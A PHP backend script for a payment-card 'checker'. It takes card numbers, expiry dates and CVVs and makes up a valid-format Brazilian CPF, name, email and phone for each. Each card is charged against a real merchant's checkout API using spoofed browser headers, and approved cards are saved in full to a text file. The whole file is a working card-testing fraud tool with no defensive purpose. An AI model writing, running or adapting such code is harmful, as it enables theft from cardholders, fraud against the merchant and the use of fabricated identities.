<?php
// language: PHP, file: api.php, target: Backend for Ty Leadx Checker

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');

// Recebe os dados do frontend
$input = json_decode(file_get_contents('php://input'), true);

if (!$input || !isset($input['numero'])) {
    echo json_encode(["success" => false, "erro" => "Dados inválidos"]);
    exit;
}

$cartao_numero = trim($input['numero']);
$cartao_mes    = str_pad(trim($input['mes']), 2, "0", STR_PAD_LEFT);
$cartao_ano    = substr(trim($input['ano']), -2); // Pega os 2 últimos dígitos
$cartao_cvv    = trim($input['cvv']);

// Gera um CPF válido dinamicamente
function gerarCPF() {
    $n = [];
    for ($i = 0; $i < 9; $i++) $n[] = rand(0, 9);
    $d1 = 0; for ($i = 0; $i < 9; $i++) $d1 += $n[$i] * (10 - $i);
    $d1 = 11 - ($d1 % 11); if ($d1 >= 10) $d1 = 0;
    $d2 = 0; for ($i = 0; $i < 9; $i++) $d2 += $n[$i] * (11 - $i);
    $d2 += $d1 * 2; $d2 = 11 - ($d2 % 11); if ($d2 >= 10) $d2 = 0;
    return implode('', $n) . $d1 . $d2;
}

$url = "https://vsl-leadx.dxsolucoes.com.br/api/checkout_transparente.php";
$nome_titular = "CLIENTE TESTE " . rand(100, 999);
$cpf = gerarCPF();
$email = "teste" . rand(1000, 9999) . "@gmail.com";

$payload = [
    "action" => "pagar_cartao",
    "cartao_ano" => $cartao_ano,
    "cartao_cvv" => $cartao_cvv,
    "cartao_mes" => $cartao_mes,
    "cartao_nome" => $nome_titular,
    "cartao_numero" => $cartao_numero,
    "cep" => "03717150",
    "cpfCnpj" => $cpf,
    "email" => $email,
    "nome" => $nome_titular,
    "numero_end" => (string)rand(10, 999),
    "order_bump" => false,
    "parcelas" => "1",
    "plano" => "mensal",
    "senha" => "Leadx2026!",
    "telefone" => "(11) 9" . rand(1000, 9999) . "-" . rand(1000, 9999)
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($payload));
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    "Content-Type: application/json",
    "User-Agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Mobile Safari/537.36",
    "Origin: https://vsl-leadx.dxsolucoes.com.br",
    "Referer: https://vsl-leadx.dxsolucoes.com.br/contratar2.php?plano=mensal"
]);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 20);

$response = curl_exec($ch);
$http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);

if ($http_code !== 200) {
    echo json_encode(["success" => false, "erro" => "Erro HTTP: " . $http_code]);
    exit;
}

$json = json_decode($response, true);

if (isset($json['success']) && $json['success'] === true) {
    // Salva o aprovado no arquivo
    $linha_salvar = "$cartao_numero|$cartao_mes|$cartao_ano|$cartao_cvv | CPF: $cpf | Email: $email\n";
    file_put_contents('aprovados.txt', $linha_salvar, FILE_APPEND);
    
    echo json_encode(["success" => true, "msg" => "Cartão Válido! Salvo no TXT."]);
} else {
    $erro = $json['erro'] ?? 'Não autorizado';
    echo json_encode(["success" => false, "erro" => $erro]);
}